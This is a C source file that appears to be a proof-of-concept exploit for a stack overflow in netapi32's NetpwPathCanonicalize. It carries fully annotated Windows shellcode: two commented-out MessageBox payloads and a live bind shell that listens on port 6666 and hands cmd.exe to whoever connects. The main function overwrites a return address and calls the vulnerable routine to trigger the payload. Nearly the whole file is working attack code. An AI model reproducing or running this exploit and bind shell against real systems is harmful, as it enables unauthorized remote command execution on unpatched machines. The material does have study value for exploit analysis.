#include <windows.h>
#include <stdio.h>
typedef void (__stdcall *MYPROC)(LPTSTR, LPTSTR, int, LPTSTR, long *, long);
/*u_char ShellCode[]=
	// ========================================================
	// 1. 压入目标函数的 ROR-7 哈希值并初始化环境
	// ========================================================
	"\xFC"								//cld                             ; 清除方向标志位 (DF=0, 字符串操作正向递增)
	"\x68\x6A\x0A\x38\x1E"    			//push    0x1E380A6A              ; 压入 MessageBoxA 的 API 哈希
	"\x68\x63\x89\xD1\x4F"    			//push    0x4FD18963              ; 压入 ExitProcess 的 API 哈希
	"\x68\x32\x74\x91\x0C"    			//push    0x0C917432              ; 压入 LoadLibraryA 的 API 哈希
	"\x8B\xF4"							//mov     esi, esp                ; ESI 指向哈希数组起始位置
	"\x8D\x7E\xF4"						//lea     edi, [esi - 0x0C]       ; EDI 用于存放解析出来的函数真实地址数组
	"\x33\xDB"							//xor     ebx, ebx                ; EBX = 0
	"\xB7\x04"							//mov     bh, 0x04                ; EBX = 0x0400 (1024 字节)
	"\x2B\xE3"							//sub     esp, ebx                ; 在栈上预留 1024 字节工作区
	
	// ========================================================
	// 2. 构造 "user32\0" 字符串并准备参数
	// ========================================================
	"\x66\xBB\x33\x32"					//mov     bx, 0x3233              ; "32"
	"\x53"								//push    ebx                     ; 压入 "32\0\0"
	"\x68\x75\x73\x65\x72"    			//push    0x72657375              ; 压入 "user" -> 栈中构成 "user32\0"
	"\x54"								//push    esp                     ; 压入参数 lpLibFileName: 指向 "user32" 字符串的指针
	
	// ========================================================
	// 3. 通过 PEB 查找 kernel32.dll 基地址
	// ========================================================
	"\x33\xD2"							//xor     edx, edx                ; EDX = 0
	"\x64\x8B\x5A\x30"					//mov     ebx, [fs:edx + 0x30]    ; EBX = PEB (进程环境块) 地址
	"\x8B\x4B\x0C"						//mov     ecx, [ebx + 0x0C]       ; ECX = PEB->Ldr (PEB_LDR_DATA)
	"\x8B\x49\x1C"						//mov     ecx, [ecx + 0x1C]       ; ECX = InInitializationOrderModuleList (首节点为 ntdll.dll)
	"\x8B\x09"							//mov     ecx, [ecx]              ; ECX = 第二个节点 (kernel32.dll 的 LDR_DATA_TABLE_ENTRY)
	"\x8B\x69\x08"						//mov     ebp, [ecx + 0x08]       ; EBP = kernel32.dll 的加载基址 (DllBase)

	// ========================================================
	// 4. API 动态哈希定位循环 (EAT 解析)
	// ========================================================
	//loc_resolve_api:
	"\xAD"								//lodsd                           ; EAX = [ESI], ESI += 4 (取出一个目标 API 的哈希值)
	"\x3D\x6A\x0A\x38\x1E"    			//cmp     eax, 0x1E380A6A         ; 是否已经完成所有 API 解析到了 ExitProcess？
	"\x75\x05"							//jne     loc_find_export         ; 否，去查找并解析当前哈希对应的 API
	"\x95"								//xchg    eax, ebp                ; 是，恢复目标函数指针
	"\xFF\x57\xF8"						//call    dword [edi - 0x08]      ; 调用 LoadLibraryA("user32")，将 user32 加载进内存
	"\x95"								//xchg    eax, ebp                ; EBP 现在变为 user32.dll 的基址，准备查找 MessageBoxA

	//loc_find_export:
	"\x60"								//pushad                          ; 保存所有通用寄存器
	"\x8B\x45\x3C"						//mov     eax, [ebp + 0x3C]       ; EAX = DOS 头中的 e_lfanew (PE 签名偏移)
	"\x8B\x4C\x05\x78"					//mov     ecx, [ebp + eax + 0x78] ; ECX = 导出表目录 RVA
	"\x03\xCD"							//add     ecx, ebp                ; ECX = 导出表结构体 VA (IMAGE_EXPORT_DIRECTORY)
	"\x8B\x59\x20"						//mov     ebx, [ecx + 0x20]       ; EBX = AddressOfNames RVA (函数名指针表)
	"\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfNames VA
	"\x33\xFF"							//xor     edi, edi                ; EDI = 函数序号索引 (从 0 开始)

	//loc_next_name:
	"\x47"								//inc     edi                     ; 索引递增
	"\x8B\x34\xBB"						//mov     esi, [ebx + edi * 4]    ; 取出当前函数名 RVA
	"\x03\xF5"							//add     esi, ebp                ; ESI = 当前函数名字符串指针
	"\x99"								//cdq                             ; EDX = 0 (作为哈希累加器)

	//loc_hash_char:
	"\x0F\xBE\x06"						//movsx   eax, byte [esi]         ; 读取函数名的一个字符
	"\x3A\xC4"							//cmp     al, ah                  ; 判断是否到字符串末尾 '\0'
	"\x74\x08"							//je      loc_compare_hash        ; 遍历完字符串，开始比对哈希
	"\xC1\xCA\x07"						//ror     edx, 7                  ; EDX 循环右移 7 位
	"\x03\xD0"							//add     edx, eax                ; 哈希值累加当前字符: hash = ROR7(hash) + char
	"\x46"								//inc     esi                     ; 指向下一个字符
	"\xEB\xF1"							//jmp     loc_hash_char

	//loc_compare_hash:
	"\x3B\x54\x24\x1C"					//cmp     edx, [esp + 0x1C]       ; 比对计算出的哈希与目标哈希 (保存在 pushad 栈上的 EAX)
	"\x75\xE4"							//jne     loc_next_name           ; 不匹配，查找下一个导出函数名
	
	//找到匹配函数后，通过序号获取函数地址
	"\x8B\x59\x24"						//mov     ebx, [ecx + 0x24]       ; EBX = AddressOfNameOrdinals RVA
	"\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfNameOrdinals VA
	"\x66\x8B\x3C\x7B"					//movzx   edi, word [ebx + edi * 2] ; DI = 该函数名对应的函数序号
	"\x8B\x59\x1C"						//mov     ebx, [ecx + 0x1C]       ; EBX = AddressOfFunctions RVA
	"\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfFunctions VA
	"\x03\x2C\xBB"						//add     ebp, [ebx + edi * 4]    ; EBP = 函数 RVA + 模块基址 = 函数绝对虚拟地址
	"\x95"								//xchg    eax, ebp                ; EAX = 目标函数真实地址
	"\x5F"								//pop     edi                     ; 恢复目标数组指针 EDI
	"\xAB"								//stosd                           ; [EDI] = EAX, EDI += 4 (保存解析得到的函数地址)
	"\x57"								//push    edi                     ; 保存当前 EDI
	"\x61"								//popad                           ; 恢复寄存器
	"\x3D\x6A\x0A\x38\x1E"    			//cmp     eax, 0x1E380A6A         ; 检查是否还有待解析的 API
	"\x75\xA9"							//jne     loc_resolve_api         ; 继续循环解析下一个 API

	// ========================================================
	// 5. 调用 MessageBoxA 与 ExitProcess
	// ========================================================	
	"\x33\xDB"							//xor     ebx, ebx                ; EBX = 0
	"\x53"								//push    ebx                     ; 字符串结尾 '\0'
	"\x68\x6F\x70\x20\x20"  			//push    0x2020706F              ; "op  "
	"\x68\x76\x75\x6C\x74"    			//push    0x746C7576              ; "vult" -> 拼接为字符串 "vultop  \0"
	"\x8B\xC4"							//mov     eax, esp                ; EAX 指向字符串 "vultop  "
	"\x53"								//push    ebx                     ; uType = 0 (MB_OK)
	"\x50"								//push    eax                     ; lpCaption = "vultop  "
	"\x50"								//push    eax                     ; lpText = "vultop  "
	"\x53"								//push    ebx                     ; hWnd = NULL
	"\xFF\x57\xFC"						//call    dword [edi - 0x04]      ; 调用 MessageBoxA(NULL, "vultop  ", "vultop  ", MB_OK)
	"\x53"								//push    ebx                     ; uExitCode = 0
	"\xFF\x57\xF8"						//call    dword [edi - 0x08]      ; 调用 ExitProcess(0)

	//填充NOP滑冲指令
	"\x90"								//nop
	"\x90"								//nop
	"\x90"								//nop
	"\x90"								//nop
	"\x90"								//nop
	"\x90"								//nop
	"\x90"								//nop
	"\x90";								//nop  */

/*u_char ShellCode[]=
	//ShellCode:
	//main:
	"\x66\x81\xEC\x04\x05"			//sub sp,0504h
	"\x8B\xEC"						//mov ebp,esp
	"\x33\xC0"						//xor eax,eax
	"\x66\xB8\x33\x32"				//mov ax,3233h
	"\x50"							//push eax
	"\x68\x75\x73\x65\x72"			//push 72657375h
	"\x66\xB8\x6D\x6D"				//mov ax,6D6Dh
	"\x50"							//push eax
	"\x99"							//cdq
	"\x64\x8B\x5A\x30"				//mov ebx,dword ptr fs:[edx+30h]
	"\x8B\x4B\x0C"					//mov ecx,dword ptr [ebx+0Ch]
	"\x8B\x49\x1C"					//mov ecx,dword ptr [ecx+1Ch]
	"\x8B\x09"						//mov ecx,dword ptr [ecx]
	"\x8B\x49\x08"					//mov ecx,dword ptr [ecx+8]
	"\x51"							//push ecx
	"\x68\x32\x74\x91\x0C"			//push 0C917432h
	"\x51"							//push ecx
	"\xB3\x01"						//mov bl,1
	"\xEB\x39"						//jmp FindFunc
 
	//MainTemp:
	"\x80\xFB\x01"					//cmp bl,1
	"\x74\x0A"						//je MainTemp1
	"\x80\xFB\x02"					//cmp bl,2
	"\x74\x15"						//je MainTemp2
	"\x80\xFB\x03"					//cmp bl,3
	"\x74\x26"						//je MainTemp3
 
	//MainTemp1:
	"\x8D\x4D\xF8"					//lea ecx,[ebp-8]
	"\x51"							//push ecx
	"\xFF\xD0"						//call eax
	"\x68\x6A\x0A\x38\x1E"			//push 1E380A6Ah
	"\x50"							//push eax
	"\xB3\x02"						//mov bl,2
	"\xEB\x1A"						//jmp FindFunc
 
	//MainTemp2:
	"\x99"							//cdq
	"\x52"							//push edx
	"\x8D\x4D\xF4"					//lea ecx,[ebp-0Ch]
	"\x51"							//push ecx
	"\x51"							//push ecx
	"\x52"							//push edx
	"\xFF\xD0"						//call eax
	"\x68\x63\x89\xD1\x4F"			//push 4FD18963h
	"\xFF\x75\xF0"					//push dword ptr [ebp-10h]
	"\xB3\x03"						//mov bl,3
	"\xEB\x04"						//jmp FindFunc
 
	//MainTemp3:
	"\x99"							//cdq
	"\x52"							//push edx
	"\xFF\xD0"						//call eax
 
 
	//FindFunc:
	"\x55"							//push ebp
	"\x8B\xEC"						//mov ebp,esp
	"\x53"							//push ebx
	"\x8B\x5D\x04"					//mov ebx,dword ptr [ebp+4]
	"\x8B\x43\x3C"					//mov eax,dword ptr [ebx+3Ch]
	"\x8B\x4C\x18\x78"				//mov ecx,dword ptr [eax+ebx+78h]
	"\x03\xCB"						//add ecx,ebx
	"\x8B\x51\x20"					//mov edx,dword ptr [ecx+20h]
	"\x03\xD3"						//add edx,ebx
	"\x33\xFF"						//xor edi,edi
 
	//FindFuncLoop:
	"\x47"							//inc edi
	"\x8B\x34\xBA"					//mov esi,dword ptr [edx+edi*4]
	"\x03\xF3"						//add esi,ebx
	"\x56"							//push esi
	"\xEB\x24"						//jmp GetHash
 
	//FindFuncTemp:
	"\x3B\x45\x08"					//cmp eax,dword ptr [ebp+8]
	"\x75\xF2"						//jne FindFuncLoop
	"\x8B\x51\x24"					//mov edx,dword ptr [ecx+24h]   AddressOfNameOrdinals
	"\x03\xD3"						//add edx,ebx
	"\x0F\xB7\x14\x7A"				//movzx edx,word ptr [edx+edi*2] edx=ordinal
	"\x8B\x41\x1C"					//mov eax,dword ptr [ecx+1Ch]   AddressOfFunctions
	"\x03\xC3"						//add eax,ebx
	"\x8B\x04\x90"					//mov eax,dword ptr [eax+edx*4] funcs[ordinal]
	"\x03\xC3"						//add eax,ebx
	"\xEB\x01"						//jmp FindFuncReturn
	"\x90"							//nop
 
	//FindFuncReturn:
	"\x5B"							//pop ebx
	"\x8B\xE5"						//mov esp,ebp
	"\x5D"							//pop ebp
	"\x83\xC4\x08"					//add esp,8
	"\xEB\x83"						//jmp MainTemp
 
 
	//GetHash:
	"\x55"							//push ebp
	"\x8B\xEC"						//mov ebp,esp
	"\x53"							//push ebx
	"\x51"							//push ecx
	"\x52"							//push edx
	"\x33\xC0"						//xor eax,eax
	"\x33\xDB"						//xor ebx,ebx
	"\x99"							//cdq
	"\x8B\x4D\x04"					//mov ecx,dword ptr [ebp+4]
 
	//HashLoop:
	"\x3A\x11"						//cmp dl,byte ptr [ecx]
	"\x74\x0C"						//je GetHashReturn
	"\xC1\xC8\x07"					//ror eax,7
	"\x0F\xBE\x19"					//movsx ebx,byte ptr [ecx]
	"\x03\xC3"						//add eax,ebx
	"\x41"							//inc ecx
	"\xEB\xF1"						//jmp HashLoop
	"\x90"							//nop
 
	//GetHashReturn
	"\x5A"							//pop edx
	"\x59"							//pop ecx
	"\x5B"							//pop ebx
	"\x8B\xE5"						//mov esp,ebp
	"\x5D"							//pop ebp
	"\x83\xC4\x04"					//add esp,4
	"\xEB\xB3";						//jmp FindFuncTemp*/

u_char ShellCode[]=
	// ========================================================
	// 1. 获取代码指针并巧借 API 哈希与字符串指令流经执行
	// ========================================================
	"\x8B\xC1"							//mov     eax, ecx                ; EAX = ECX (进入 Shellcode 时的代码基地址)
	"\x83\xC0\x05"						//add     eax, 5                  ; EAX += 5 (指向紧随其后的 8 字节目标 API 哈希表)
	"\x59"								//pop     ecx                     ; [哈希兼指令] 0x59 (LoadLibraryA 哈希): 弹出无关栈顶到 ECX
	"\x81\xC9\xD3\x62\x30\x20"			//or      ecx, 0x203062D3         ; [哈希兼指令] 包含 0x81(CreateProcessA), 0xC9(ExitProcess), 0xD3(WSAStartup), 0x62(WSASocketA), 0x30(bind), 0x20(listen)
	"\x41"								//inc     ecx                     ; [哈希兼指令] 0x41 (accept 哈希): 无害自增
	"\x43"								//inc     ebx                     ; [字符兼指令] 0x43 ('C'): 无害自增
	"\x4D"								//dec     ebp                     ; [字符兼指令] 0x4D ('M'): 无害自减
	"\x64\x99"							//cdq                             ; [字符兼指令] 0x64 ('d') 前缀 + 0x99 (cdq): 清零 EDX (因为 EAX 为正数)
	"\x96"								//xchg    esi, eax                ; ESI = EAX (ESI 指向哈希表首地址)
	"\x8D\x7E\xE8"						//lea     edi, [esi - 0x18]       ; EDI 指向解析出的 8 个函数指针存放数组 (预留 24 字节)

	// ========================================================
	// 2. 通过 PEB 查找 kernel32.dll 基地址
	// ========================================================
	"\x64\x8B\x5A\x30"					//mov     ebx, [fs:edx + 0x30]    ; EBX = PEB (进程环境块) 地址 (此时 EDX=0)
	"\x8B\x4B\x0C"						//mov     ecx, [ebx + 0x0C]       ; ECX = PEB->Ldr (PEB_LDR_DATA)
	"\x8B\x49\x1C"						//mov     ecx, [ecx + 0x1C]       ; ECX = InInitializationOrderModuleList (首节点为 ntdll.dll)
	"\x8B\x09"							//mov     ecx, [ecx]              ; ECX = 第二个节点 (kernel32.dll 的 LDR 节点)
	"\x8B\x69\x08"						//mov     ebp, [ecx + 0x08]       ; EBP = kernel32.dll 的加载基址 (DllBase)

	// ========================================================
	// 3. 栈上预留工作区并构造 "ws2_32\0" 模块名参数
	// ========================================================
	"\xB6\x07"							//mov     dh, 0x07                ; EDX = 0x0700 (1792 字节)
	"\x2B\xE2"							//sub     esp, edx                ; 在栈上开辟 1792 字节工作缓冲区
	"\x66\xBA\x33\x32"					//mov     dx, 0x3233              ; "32"
	"\x52"								//push    edx                     ; 压入 "32\0\0"
	"\x68\x77\x73\x32\x5F"				//push    0x5F327377              ; 压入 "ws2_" -> 栈中拼成完整字符串 "ws2_32\0"
	"\x54"								//push    esp                     ; 压入 lpLibFileName: 指向 "ws2_32" 字符串的指针

	// ========================================================
	// 4. API 动态哈希定位循环 (EAT 导出表解析)
	// ========================================================
	//loc_resolve_api:
	"\xAC"								//lodsb                           ; AL = [ESI], ESI++ (读取一个目标 API 单字节哈希值)
	"\x3C\xD3"							//cmp     al, 0xD3                ; 是否已定位到 WSAStartup (0xD3)？
	"\x75\x06"							//jne     loc_find_export         ; 否，直接在当前模块 (kernel32) 中查找导出函数
	"\x95"								//xchg    ebp, eax                ; 是，备份基址并让 EAX = kernel32 基址
	"\xFF\x57\xF4"						//call    dword [edi - 0x0C]      ; 调用已解析的 LoadLibraryA("ws2_32") 加载网络库
	"\x95"								//xchg    ebp, eax                ; EBP = ws2_32.dll 基地址 (后续转为在 ws2_32 中查找 API)
	"\x57"								//push    edi                     ; 保存 EDI (ws2_32 函数指针表起始位置，供后续 pop esi 使用)

	//loc_find_export:
	"\x60"								//pushad                          ; 保存所有通用寄存器
	"\x8B\x45\x3C"						//mov     eax, [ebp + 0x3C]       ; EAX = DOS 头中的 e_lfanew (PE 签名偏移)
	"\x8B\x4C\x28\x78"					//mov     ecx, [ebp + eax + 0x78] ; ECX = 导出表目录 RVA
	"\x03\xCD"							//add     ecx, ebp                ; ECX = 导出表结构体 VA (IMAGE_EXPORT_DIRECTORY)
	"\x8B\x59\x20"						//mov     ebx, [ecx + 0x20]       ; EBX = AddressOfNames RVA (函数名指针表)
	"\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfNames VA
	"\x33\xFF"							//xor     edi, edi                ; EDI = 导出函数名索引 (从 0 开始)

	//loc_name_next:
	"\x47"								//inc     edi                     ; EDI++ (遍历下一个函数名)
	"\x8B\x34\xBB"						//mov     esi, [ebx + edi*4]      ; ESI = 函数名 RVA
	"\x03\xF5"							//add     esi, ebp                ; ESI = 函数名字符串 VA 指针
	"\x99"								//cdq                             ; EDX = 0 (哈希累加器清零)

	//loc_hash_char:
	"\xAC"								//lodsb                           ; AL = [ESI], ESI++ (取函数名字符)
	"\x34\x71"							//xor     al, 0x71                ; AL ^= 0x71 (异或混淆)
	"\x2A\xD0"							//sub     dl, al                  ; DL -= AL (累减计算哈希值)
	"\x3C\x71"							//cmp     al, 0x71                ; 检查原字符是否为 '\0' (0x00 ^ 0x71 = 0x71)
	"\x75\xF7"							//jne     loc_hash_char           ; 未到字符串末尾，继续哈希计算
	"\x3A\x54\x24\x1C"					//cmp     dl, [esp + 0x1C]        ; 比较计算出的哈希 DL 与目标哈希 (pushad 中的 EAX 备份)
	"\x75\xEA"							//jne     loc_name_next           ; 不匹配，查找下一个导出函数

	// 匹配成功，根据序号获取虚拟地址 (VA)
	"\x8B\x59\x24"						//mov     ebx, [ecx + 0x24]       ; EBX = AddressOfNameOrdinals RVA
	"\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfNameOrdinals VA (序号表)
	"\x66\x8B\x3C\x7B"					//mov     di, [ebx + edi*2]       ; DI = 目标函数的导出序号
	"\x8B\x59\x1C"						//mov     ebx, [ecx + 0x1C]       ; EBX = AddressOfFunctions RVA
	"\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfFunctions VA (地址表)
	"\x03\x2C\xBB"						//add     ebp, [ebx + edi*4]      ; EBP = 函数 RVA + 模块基址 = 函数实际虚拟地址 VA
	"\x95"								//xchg    ebp, eax                ; EAX = 函数真实地址
	"\x5F"								//pop     edi                     ; 弹出暂存的 EDI
	"\xAB"								//stosd                           ; [EDI] = EAX, EDI += 4 (将函数地址存入数组)
	"\x57"								//push    edi                     ; 将递增后的 EDI 压回栈顶供 popad 恢复
	"\x61"								//popad                           ; 恢复所有寄存器 (EDI 包含更新后的写入指针)
	"\x3B\xF7"							//cmp     esi, edi                ; 是否完成所有 8 个 API 解析 (24 字节差距收敛归零)？
	"\x75\xB4"							//jne     loc_resolve_api         ; 未完成，继续循环解析下一个 API

	// ========================================================
	// 5. 初始化 Winsock 并创建套接字
	// ========================================================
	"\x5E"								//pop     esi                     ; ESI = 步骤 4 中压入的 ws2_32 API 表起始地址
	"\x54"								//push    esp                     ; 压入 lpWSAData (指向栈上缓冲区)
	"\x6A\x02"							//push    2                       ; 压入 wVersionRequested = 2
	"\xAD"								//lodsd                           ; EAX = [ESI], ESI += 4 (取出 WSAStartup 指针)
	"\xFF\xD0"							//call    eax                     ; 调用 WSAStartup(0x02, &wsadata)
	"\x88\x46\x13"						//mov     byte ptr [esi + 0x13], al; 在 "cmd" 字符串末尾写入 '\0' (AL=0, 构成 "cmd\0")
	"\x8D\x48\x30"						//lea     ecx, [eax + 0x30]       ; ECX = 0x30 (清零 48*4 = 192 字节，准备 STARTUPINFO)
	"\x8B\xFC"							//mov     edi, esp                ; EDI = ESP
	"\xF3\xAB"							//rep stosd                       ; memset(esp, 0, 192): 将栈结构体区域全部清零
	"\x40"								//inc     eax                     ; EAX = 1 (SOCK_STREAM)
	"\x50"								//push    eax                     ; 压入 type = SOCK_STREAM (1)
	"\x40"								//inc     eax                     ; EAX = 2 (AF_INET)
	"\x50"								//push    eax                     ; 压入 af = AF_INET (2) (其余参数由栈上的 0 填充)
	"\xAD"								//lodsd                           ; EAX = [ESI], ESI += 4 (取出 WSASocketA 指针)
	"\xFF\xD0"							//call    eax                     ; 调用 WSASocketA(AF_INET, SOCK_STREAM, 0, NULL, 0, 0)
	"\x95"								//xchg    ebp, eax                ; EBP = 服务端 Socket 句柄

	// ========================================================
	// 6. 绑定端口 6666、开启监听并等待客户端连接
	// ========================================================
	"\xB8\x02\xFF\x1A\x0A"				//mov     eax, 0x0A1AFF02         ; 准备 sockaddr_in 结构数据: 端口 1A 0A, 协议族 02
	"\x32\xE4"							//xor     ah, ah                  ; 清零 AH -> EAX = 0x0A1A0002 (sin_port=0x1A0A即6666, sin_family=AF_INET)
	"\x50"								//push    eax                     ; 压入 sockaddr_in (sin_addr 借用栈上已清零的 0.0.0.0 INADDR_ANY)
	"\x54"								//push    esp                     ; 压入 name 参数: 指向 sockaddr_in 结构体的指针

	//loc_socket_loop (巧妙复用调用 bind -> listen -> accept):
	"\x55"								//push    ebp                     ; 压入套接字句柄 s
	"\xAD"								//lodsd                           ; EAX = [ESI], ESI += 4 (依次读取 bind -> listen -> accept 指针)
	"\xFF\xD0"							//call    eax                     ; 执行 bind(s, ...) / listen(s, ...) / accept(s, ...)
	"\x85\xC0"							//test    eax, eax                ; 测试返回值: bind 和 listen 成功返回 0；accept 成功返回非零客户端 Socket
	"\x74\xF8"							//je      loc_socket_loop         ; 返回值为 0 则继续调用下一个函数 (bind -> listen -> accept)

	// ========================================================
	// 7. 重定向标准输入/输出/错误并启动 cmd.exe 绑定 Shell
	// ========================================================
	"\xFE\x44\x24\x2D"					//inc     byte ptr [esp + 0x2D]   ; STARTUPINFO.dwFlags |= STARTF_USESTDHANDLES (设置 0x00000100)
	"\x83\xEF\x6C"						//sub     edi, 0x6C               ; EDI 重新定位至 STARTUPINFO 中的标准句柄字段
	"\xAB"								//stosd                           ; STARTUPINFO.hStdError  = 客户端套接字 (EAX)
	"\xAB"								//stosd                           ; STARTUPINFO.hStdOutput = 客户端套接字 (EAX)
	"\xAB"								//stosd                           ; STARTUPINFO.hStdInput  = 客户端套接字 (EAX)
	"\x58"								//pop     eax                     ; EAX = 0 (用于压入 NULL 参数)
	"\x54"								//push    esp                     ; 压入 lpProcessInformation (指向 PROCESS_INFORMATION 缓冲区)
	"\x54"								//push    esp                     ; 压入 lpStartupInfo (指向配置好的 STARTUPINFO 结构体)
	"\x50"								//push    eax                     ; 压入 lpCurrentDirectory = NULL
	"\x50"								//push    eax                     ; 压入 lpEnvironment = NULL
	"\x50"								//push    eax                     ; 压入 dwCreationFlags = 0
	"\x54"								//push    esp                     ; 压入 bInheritHandles = TRUE (指向栈有效地址，非零即为 TRUE)
	"\x50"								//push    eax                     ; 压入 lpThreadAttributes = NULL
	"\x50"								//push    eax                     ; 压入 lpProcessAttributes = NULL
	"\x56"								//push    esi                     ; 压入 lpCommandLine: 指向前面构造好的 "cmd\0" 字符串
	"\x50"								//push    eax                     ; 压入 lpApplicationName = NULL
	"\xFF\x56\xE4"						//call    dword [esi - 0x1C]      ; 调用 CreateProcessA(NULL, "cmd", ..., &si, &pi)
	"\xFF\x56\xE8"						//call    dword [esi - 0x18]      ; 调用 ExitProcess(0) 退出当前进程

	// ========================================================
	// 8. 填充与对齐区 (NOP Sled)
	// ========================================================
	"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
	"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
	"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
	"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
	
	
int main()
{
	char arg_1[0x2E0];
	char arg_2[0x420];
	int arg_3=0x420;
	char arg_4[0x140];
	long arg_5=44;

	HMODULE LibHandle = LoadLibrary("netapi32.dll");
	MYPROC func = (MYPROC)GetProcAddress(LibHandle,"NetpwPathCanonicalize");
	memset(arg_1,0,sizeof(arg_1));
	memset(arg_1,0x90,sizeof(arg_1)-2);
	memset(arg_4,0,sizeof(arg_4));
	memset(arg_4,'a',sizeof(arg_4)-2);
	
	memcpy(arg_4,ShellCode,sizeof(ShellCode));
	printf("%d",sizeof(ShellCode));
	arg_1[0x2D8]=0x1A;
	arg_1[0x2D9]=0x75;
	arg_1[0x2DA]=0x11;
	arg_1[0x2DB]=0x75;
	(func)(arg_1,arg_2,arg_3,arg_4,&arg_5,0);
	printf("Hello World!");
	FreeLibrary(LibHandle);
	return 0;
}